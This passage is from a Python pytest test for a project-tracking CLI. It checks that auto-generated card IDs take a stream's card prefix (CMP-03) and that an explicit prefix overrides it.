            "repo_id": "stream-pfx",
            "streams": [
                {
                    "id": "company",
                    "title": "Company",
                    "kind": "epic_stream",
                    "path": "specs/STREAMS/company/EPIC_001_CMP",
                    "card_id_prefix": "CMP",
                    "private": False,
                }
            ],
        },
    )
    ep = epic_mod.load_epic(ep_dir)
    epic_mod.new_card(ep, "CMP-01", "Seed 1", "WCH")
    epic_mod.new_card(ep, "CMP-02", "Seed 2", "WCH")

    monkeypatch.chdir(repo)
    rc = epic_mod.main(
        [
            "card",
            "--repo",
            str(repo),
            "--epic",
            str(ep_dir),
            "--auto-id",
            "--stage",
            "WCH",
            "--title",
            "Watch item",
            "--scope",
            "Watch company stream",
            "--acceptance",
            "Created with CMP-03 and stage WCH",
            "--json",
        ]
    )
    out = json.loads(capsys.readouterr().out)
    assert rc == 0, out
    assert out["cards"][0]["id"] == "CMP-03"
    assert out["cards"][0]["stage"] == "WCH"
    card_txt = (ep_dir / "_eos" / "work" / "CMP-03.md").read_text(encoding="utf-8")
    assert "id: CMP-03" in card_txt
    assert "stage: WCH" in card_txt

    # Explicit --id-prefix still overrides stream card_id_prefix
    cid_override, stg_override = epic_mod._next_auto_card_id(ep, stage="WCH", id_prefix="WCH")
    assert cid_override == "WCH-01"
    assert stg_override == "WCH"
